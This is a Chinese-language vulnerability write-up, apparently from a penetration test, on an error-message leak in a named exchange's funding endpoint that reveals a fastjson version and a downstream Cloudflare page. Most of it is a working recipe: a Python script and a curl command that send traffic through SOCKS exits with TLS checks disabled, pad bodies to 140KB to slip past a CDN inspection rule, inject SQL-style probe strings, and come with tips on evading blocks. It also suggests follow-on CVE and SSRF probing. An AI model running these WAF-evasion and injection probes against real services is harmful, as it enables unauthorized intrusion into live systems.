# Aivora funding /funding/api/wasabi/v2/saveHolderInfo 异常回显下游 CF 403 与 fastjson 版本

分类：info-leak（CWE-209 错误消息信息泄露）／severity: low
入口：`POST https://ws.aivora.com/funding/api/wasabi/v2/saveHolderInfo`
（Host: ws.aivora.com + X-Forwarded-Host: api.aivora.com → 上游 api.aivora.com 的 funding-api）

## 1. 前置条件（缺一不可）

1. 任意已登录账号的 `exchange-token`（普通用户即可，本例自控 uid=<ACCOUNT_UID>；
   验活：`GET /spot/api/common/user_info` 空体 + 该票 → 200 / ~5.9KB / code=0）。
2. 一条能直达边缘 `104.166.162.42:443` 且以 **SNI=ws.aivora.com** 建 TLS 的出口
   （本例 socks4a `<SOCKS_EXIT>:4145`；直连易被边缘 429）。
3. 固定客户端头（缺任一项可能提前 401/404）：

```
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
exchange-token: <EXCHANGE_TOKEN>
Content-Type: application/json
```

4. **请求体需 140KB 级垫片字段**。CW（华为云 CDN）体内容规则在 8KB pad 时仍判 429，
   只有 140KB 级 pad 才能进应用层（本例 140000 字节）。

## 2. 请求体构造

字段顺序很关键：**把要打的值放在 JSON 的最后一个字段**，垫片字段名用随机 10 个小写字母。

```
{
  "<rand10>": "A" x 140000,
  "cardTypeId": 111031,
  "cardModel": "B2C",
  "firstName": "Wei",
  "lastName": "Lao",
  "email": "<REDACTED_EMAIL>",
  "areaCode": "+65",
  "mobile": "<MOBILE>",
  "country": "SG",
  "occupation": "15-1131",
  "idFrontId": "common/image/<name>.jpg",
  "idBackId":  "common/image/<name>.jpg",
  "idHoldId":  "common/image/<name>.jpg"
}
```
体长基线约 140900B；把 `idFrontId`（或 idBackId / idHoldId）换成载荷后约 141051B。

## 3. 载体（python313，socks4a + 原生 TLS，SNI=ws.aivora.com）

```python
# carrier.py  —— 直接对边缘 IP 发包，SNI 用域名，Host 头用域名
import json, random, string, socks, socket, ssl, http.client

EDGE_IP   = "104.166.162.42"
SOCKS4A   = ("<SOCKS_EXIT>", 4145)
SNI       = "ws.aivora.com"
PATH      = "/funding/api/wasabi/v2/saveHolderInfo"
TOKEN     = "<EXCHANGE_TOKEN>"
PAD_KEY   = "".join(random.choices(string.ascii_lowercase, k=10))

H = {
    "Host": "ws.aivora.com",
    "X-Forwarded-Host": "api.aivora.com",
    "platform": "ANDROID",
    "exchange-client": "app",
    "x-app-version": "5.6.5",
    "exchange-token": TOKEN,
    "Content-Type": "application/json",
    "Connection": "close",
}

def make_body(last_field: str, last_value: str, pad: int = 140000) -> bytes:
    b = {
        PAD_KEY: "A" * pad,
        "cardTypeId": 111031, "cardModel": "B2C",
        "firstName": "Wei", "lastName": "Lao",
        "email": "<REDACTED_EMAIL>", "areaCode": "+65",
        "mobile": "<MOBILE>", "country": "SG", "occupation": "15-1131",
        "idFrontId": "common/image/x.jpg",
        "idBackId":  "common/image/x.jpg",
        "idHoldId":  "common/image/x.jpg",
    }
    b[last_field] = last_value          # ★ 放最后，顺序即序列化顺序
    return json.dumps(b, separators=(",", ":")).encode()

def send(body: bytes):
    s = socks.socksocket()
    s.set_proxy(socks.SOCKS4, *SOCKS4A)
    s.settimeout(30)
    s.connect((EDGE_IP, 443))
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ss = ctx.wrap_socket(s, server_hostname=SNI)   # ★ SNI 必须是域名
    conn = http.client.HTTPSConnection(SNI, 443)
    conn.sock = ss
    conn.request("POST", PATH, body=body, headers=H)
    r = conn.getresponse()
    return r.status, r.read()

if __name__ == "__main__":
    # ① 基线
    st, bd = send(make_body("idFrontId", "common/image/x.jpg"))
    print("baseline", st, len(bd), bd[:200])
    # ② 触发
    st, bd = send(make_body("idFrontId", "1'/**/||/**/'1'='1"))
    print("trigger ", st, len(bd), bd.decode("utf-8", "replace")[:900])
    # ③ 真假对照
    st, bd = send(make_body("idFrontId", "1'/**/||/**/'1'='2"))
    print("false   ", st, len(bd), bd.decode("utf-8", "replace")[:900])
    # ④ 无 pad 对照
    st, bd = send(make_body("idFrontId", "1'/**/||/**/'1'='1", pad=0))
    print("no-pad  ", st, len(bd), bd[:200])
```

curl 等价（先把 body 落盘）：

```bash
# 生成 body（python 见上，写到 body.json），然后：
curl.exe -sS -k --noproxy '*' \
  -x socks4a://<SOCKS_EXIT>:4145 \
  --resolve ws.aivora.com:443:104.166.162.42 \
  -H 'Host: ws.aivora.com' -H 'X-Forwarded-Host: api.aivora.com' \
  -H 'platform: ANDROID' -H 'exchange-client: app' -H 'x-app-version: 5.6.5' \
  -H 'exchange-token: <EXCHANGE_TOKEN>' -H 'Content-Type: application/json' \
  --data-binary @body.json \
  -D hdr.txt -o body.out -w '%{http_code} %{size_download}\n' \
  https://ws.aivora.com/funding/api/wasabi/v2/saveHolderInfo
```

## 4. 判据（实测锚值）

| 发次 | 条件 | 状态/长度 | sha1(body) |
|---|---|---|---|
| ① | 140KB pad + 三 *Id 均为良性路径串 | 200 / 110B | 192f2295c9c03463 |
| ② | pad + `idFrontId="1'/**/||/**/'1'='1"`（末字段） | 200 / 1814B | b2f3a56f1041fab7 |
| ③ | 同 ② 改 `'1'='2` | 200 / 1814B | b9f6eff3…（仅 CF ray 不同） |
| ④ | 同 ② 去掉 pad（~900B） | **429 / 100B** | `{"event_id":"02-clou-…","error_msg":"Access denied."}` |
| ⑤ | idBackId / idHoldId 真假各一对 | 全部 200 / 1814B | 同模板 |
| ⑥ | 换出口 <SOCKS_EXIT2> 复投 ② | 200 / 1814B | 8d99c04a2a381e0c |

②的响应体（节选）：

```json
{"code":"-1","msg":"illegal fieldName input60, offset 1, character <, line 1, column 1, fastjson-version 2.0.61 <html>\r\n<head><title>403 Forbidden</title></head>\r\n<body>\r\n<center><h1>403 Forbidden</h1></center>\r\n<script>…window.__CF$cv$params={r:'a5833fc57d846bed',t:'MTc5NDI5NDc0OQ=='}…/cdn-cgi/challenge-platform/scripts/jsd/main.js…","data":null,"message":null,"succ":false}
```

**成立三件套（必须同现）**：`200` + 体长 `1814B` 量级 + msg 同时含 `fastjson-version 2.0.61` 与 `<title>403 Forbidden</title>` / `__CF$cv$params`。

**不构成 SQLi 的判据**：真/假布尔（`'1'='1` vs `'1'='2`）响应长度、模板逐字相同，仅 CF ray/时间戳不同 ⇒ 无布尔分叉。该 1814B 锚反而可用来排除“注入命中”的误判。

## 5. 失败原因排查

- **429 / 100B `Access denied.`**：请求根本没到应用层，被 CW 体内容规则拦。→ pad 加到 140KB 级；确认 pad 字段是 JSON 顶层字符串且键名随机 10 字母。
- **110B `The ID-front or ID-back or ID-face file is wrong`**：到了应用层但值没被拼进下游调用。→ 确认载荷放在 JSON 最后一个字段、体长 ~141KB；确认三个 *Id 至少一个承载载荷。
- **401 / `Token cannot be empty` 一类**：票或头不全。→ 补齐 `exchange-token` 与全部五项客户端头。
- **直接 403 / 5xx（非 1814B 模板）**：出口或边缘策略不同。→ 换出口重试，或确认 `--resolve` 指向的边缘 IP 仍有效。
- **响应 ~110B 且 msg 无 fastjson 字样但状态 200**：说明下游这次没被 CF challenge（或值没触发下游调用），换 `|` / `<` 等字符重试。

## 6. 影响与延伸

- 泄露 **fastjson 精确版本 2.0.61**：可直接对映 fastjson2 autotype / AutoType 黑名单历史 CVE 面做后续验证（本条不主张可利用）。
- 泄露**调用拓扑**：funding-api 下游存在一层 Cloudflare 前置的服务（403 challenge 页带 `__CF$cv$params`）。
- 泄露异常处理器行为：非受控输入 → 下游 HTML → 解析异常 → 原文进业务 msg。同类“客户端值拼进下游 HTTP 调用”的 handler 都可按此模板探（找 *Id、url、callback 一类字段）。
- 不直接取数据、不提升权限，故 severity 记 low；但它是判断其它利用面（SQLi/SSRF）真假的重要对照锚。

## 7. 已证否 / 边界

- ❌ 不是 SQL 注入：布尔真/假同长同模板，20 枪零分叉。
- ❌ 不依赖出口：换出口后 1814B 同锚复现。
- ❌ 无 pad 不可复现：429/100B，pad 是该 CW 规则下的必要条件。
- ⚠️ 1814B 中的 CF ray / 时间戳每次不同，**不要拿整体 sha1 做相等判定**，用长度 + msg 关键字判定。

## 8. 取证产物（原始记录位置）

task#2 产物目录：`run.py`、`chan.py`、`probe.jsonl`、`matrix.tsv`、`bodies/`、`raw/`、`kycid6.md`。